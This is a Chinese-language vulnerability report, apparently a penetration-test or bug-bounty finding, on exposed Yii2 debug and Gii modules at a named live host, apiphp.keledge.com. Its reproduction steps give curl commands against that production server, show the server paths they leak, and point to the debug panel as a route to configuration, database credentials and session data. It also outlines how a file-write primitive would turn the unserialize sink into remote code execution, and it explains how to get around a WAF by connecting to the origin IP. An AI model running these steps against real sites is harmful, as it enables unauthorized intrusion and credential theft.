# Yii2 Debug + Gii 调试模块暴露 + 全路径泄露 + 反序列化 sink（apiphp.keledge.com）

## 前置条件
- 无需任何登录态 / Cookie / Token
- 目标后端：Yii2（yiisoft/yii2 + yiisoft/yii2-debug），PHP 8.2.35，入口 api/web/index.php，app=kezhi_php_api
- 影响面：生产环境误开启 Yii2 debug 与 gii 模块，均无 IP 限制、未鉴权对外暴露调试路由、内部源码绝对路径与反序列化 sink

## 复现步骤

### 1) 任意后端请求拿最新 X-Debug-Tag（根路径或任意 /v1/api/* 均可）
```bash
curl -sk -i -X POST https://apiphp.keledge.com/v1/api/userinfo/login \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'account=test&password=test'
```
实测响应（摘要）：
```
HTTP/1.1 200 OK
X-Powered-By: PHP/8.2.35
X-Debug-Tag: 6af43a6f8de8a
X-Debug-Link: /debug/default/view?tag=6af43a6f8de8a

{"Success":false,"Code":14,"Description":"缺少参数:DeviceToken","Data":null}
```
判据：响应头出现 `X-Debug-Tag` / `X-Debug-Link` 即代表 Debug 模块启用并向客户端暴露调试路由；`X-Powered-By` 泄露 PHP 精确版本。

### 2) 用最新 tag 访问 Debug 面板（真实 tag → 500 泄露绝对路径）
```bash
curl -sk "https://apiphp.keledge.com/debug/default/view?tag=6af43a6f8de8a"
```
实测响应：HTTP 500，错误栈泄露服务器源码绝对路径：
```
An Error occurred while handling another error:
yii\base\InvalidArgumentException: The file or directory to be published does not exist:
/kingchannels/project/kezhi/php/kezhi_php_api/vendor/bower/jquery/dist
in /kingchannels/project/kezhi/php/kezhi_php_api/vendor/yiisoft/yii2/web/AssetManager.php:476
```
判据：错误栈中出现目标服务器源码绝对路径（`/kingchannels/project/...`）即判定全路径泄露成立。此 500 本质是 Debug 面板能读取到该 tag 的 debug 数据、但页面渲染所需 bower 前端资源缺失导致，反而进一步泄露内部目录结构与框架版本。

### 3) 无效 tag 判据（证明 debug 路由可读、按 tag 取数据）
```bash
curl -sk "https://apiphp.keledge.com/debug/default/view?tag=deadbeef00000"
```
实测响应：
```
yii\web\NotFoundHttpException: Unable to find debug data tagged with 'deadbeef00000'
in .../vendor/yiisoft/yii2-debug/src/controllers/DefaultController.php:203
```

### 4) Gii 代码生成模块同样未鉴权挂载
```bash
curl -sk "https://apiphp.keledge.com/gii"
```
实测响应：HTTP 500（同类 bower/jquery 资源异常），证明 Gii 模块已挂载且未鉴权。

## 反序列化 sink（后续利用关键）
debug 模块读取 debug 数据的链路为：
```
DefaultController::actionView($tag) -> loadData() -> unserialize(file_get_contents(runtime/debug/<tag>.data))
```
该 sink 已确认存活。debug 面板可读意味着可翻取该 tag 对应的 config/DB 凭据、请求日志、会话内容；若进一步获得写 `runtime/debug/<tag>.data` 的原语，可转反序列化 RCE。

## 判定要点
- `X-Debug-Link` 头 = Debug 模块已启用（正常生产应关闭 YII_DEBUG 与 debug 模块）
- 访问 `/debug/default/view?tag=<fresh>` 能读到 debug 数据或报错泄露绝对路径 = 面板对外可读
- 无效 tag 返回 `Unable to find debug data tagged with '...'` = 路由可读、按 tag 取数
- `/gii` 500 bower 资源异常 = Gii 模块已挂载
- tag 随每次请求刷新，复用旧 tag 可能 404

## 失败常见原因
1. tag 过期：Debug 面板只保留最近若干请求的 tag，需先重新发一次 API 请求拿最新值
2. WAF/CDN 剥离响应头：用直连源站 IP + `--resolve host:443:ip` 重试
3. Debug 路由别名被改写：尝试 `/index.php?r=debug/default/view` 等 Yii2 原生路由形式